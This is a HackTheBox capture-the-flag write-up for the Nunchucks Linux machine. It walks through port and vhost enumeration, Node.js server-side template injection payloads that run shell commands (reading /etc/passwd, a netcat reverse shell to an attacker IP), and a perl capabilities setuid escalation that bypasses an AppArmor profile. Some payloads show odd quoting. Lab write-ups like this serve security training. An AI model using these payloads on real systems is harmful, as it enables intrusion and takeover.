---
title: "Nunchucks HackTheBox Writeup: Node.js SSTI and AppArmor Bypass"
description: >-
  Nunchucks HackTheBox Easy Linux machine writeup covering NodeJS SSTI (Server
  Side Template Injection), AppArmor Profile Bypass (Privilege Escalation), with
  practical enumeration, exploitation, foothol
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - nunchucks
  - nodejs-ssti-server-side-template-injection
  - apparmor-profile-bypass-privilege-escalation
  - penetration-testing
  - privilege-escalation
---

# Nunchucks

{% hint style="warning" %}
**Skills:**

* NodeJS SSTI (Server Side Template Injection)
* AppArmor Profile Bypass (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (714).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (715).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:** Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.122 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (716).png" alt=""><figcaption></figcaption></figure>

**Analysis of open ports with extractport:** Using the extractport function to synthetically display open ports and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/image (717).png" alt=""><figcaption></figcaption></figure>

**Scanning the port version with Nmap:** Using Nmap to scan the port version and extracting the information into the "targeted" file:

```bash
nmap -sCV -p22,80,443 10.10.11.122 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (718).png" alt=""><figcaption></figcaption></figure>

To resolve domain names into IP addresses via DNS, insert the domain name associated with its IP address into the `/etc/hosts` file.

<figure><img src="../../../.gitbook/assets/image (713).png" alt="" width="563"><figcaption></figcaption></figure>

### Port 443 - HTTPS

<figure><img src="../../../.gitbook/assets/image (2868).png" alt=""><figcaption></figcaption></figure>

We find a login panel, but no known credentials.

<figure><img src="../../../.gitbook/assets/image (690).png" alt="" width="563"><figcaption></figcaption></figure>

### VHost Fuzzing - Gobuster

We perform **fuzzing** of subdomains to identify possible hidden services:

```bash
gobuster vhost -u https://nunchucks.htb/ --append-domain -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 100 -k
```

<figure><img src="../../../.gitbook/assets/image (691).png" alt=""><figcaption></figcaption></figure>

We find the subdomain **store.nunchucks.htb**.

<figure><img src="../../../.gitbook/assets/image (692).png" alt=""><figcaption></figcaption></figure>

## Vulnerability SSTI (Node.js)

We notice a functionality allowing you to enter an email to subscribe to a newsletter. The server response directly displays our entry, suggesting a possible **Server-Side Template Injection (SSTI)**.

<figure><img src="../../../.gitbook/assets/image (693).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (694).png" alt=""><figcaption></figcaption></figure>

#### Vulnerability Testing

We intercept the request with **Burp Suite** and test a classic SSTI:

<figure><img src="../../../.gitbook/assets/image (695).png" alt=""><figcaption></figcaption></figure>

```json
{{9*9}}
```

If the response shows `81`, then the application is vulnerable, which is the case here.

<figure><img src="../../../.gitbook/assets/image (696).png" alt=""><figcaption></figcaption></figure>

### Read `/etc/passwd`

We use the following payload to display the content of `/etc/passwd`:

{% code overflow="wrap" %}
```python
{{range.constructor(/"return global.process.mainModule.require('child_process').execSync('tail /etc/passwd')/"))}}
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (697).png" alt=""><figcaption></figcaption></figure>

#### Recovery of the current user

{% code overflow="wrap" %}
```python
{{range.constructor(/"return global.process.mainModule.require('child_process').execSync('whoami')/")()}}
```
{% endcode %}

We get `david`.

<figure><img src="../../../.gitbook/assets/image (698).png" alt=""><figcaption></figcaption></figure>

### Reverse Shell via SSTI (Node.js)

Starting listening on port **4444**:

```bash
nc -nlvp 4444
```

Send the reverse shell payload:

{% code overflow="wrap" %}
```python
{{range.constructor(/"return global.process.mainModule.require('child_process').execSync('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.28 4444 >/tmp/f')/")()}}
```
{% endcode %}

Access to the target machine

<figure><img src="../../../.gitbook/assets/image (699).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt

<figure><img src="../../../.gitbook/assets/image (700).png" alt="" width="517"><figcaption></figcaption></figure>

#### Terminal Stabilization

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## Privilege EscalationS

### Exploitation of **Capabilities** on Perl

{% embed url="https://gtfobins.github.io/gtfobins/perl/#capabilities" %}

We list the **capabilities** available:

```bash
getcap -r / 2>/dev/null
```

We notice that `perl` has special permissions.

<figure><img src="../../../.gitbook/assets/image (705).png" alt=""><figcaption></figcaption></figure>

**Executing a command as root**

```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "whoami";'
```

We get **root**.

<figure><img src="../../../.gitbook/assets/image (706).png" alt=""><figcaption></figcaption></figure>

### AppArmor Bypass

```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash -p";'
```

<figure><img src="../../../.gitbook/assets/image (707).png" alt=""><figcaption></figcaption></figure>

The `/usr/bin/perl` binary is restricted by **AppArmor**

<figure><img src="../../../.gitbook/assets/image (708).png" alt=""><figcaption></figcaption></figure>

Exploit a known [AppArmor bug](https://bugs.launchpad.net/apparmor/+bug/1911431) to bypass the restriction by creating a script:

```basic
#!/usr/bin/perl
use POSIX qw(setuid);
POSIX::setuid(0);
exec "/bin/bash";
```

<figure><img src="../../../.gitbook/assets/image (710).png" alt=""><figcaption></figcaption></figure>

### Flaf root.txt :)

<figure><img src="../../../.gitbook/assets/image (711).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (712).png" alt="" width="525"><figcaption></figcaption></figure>
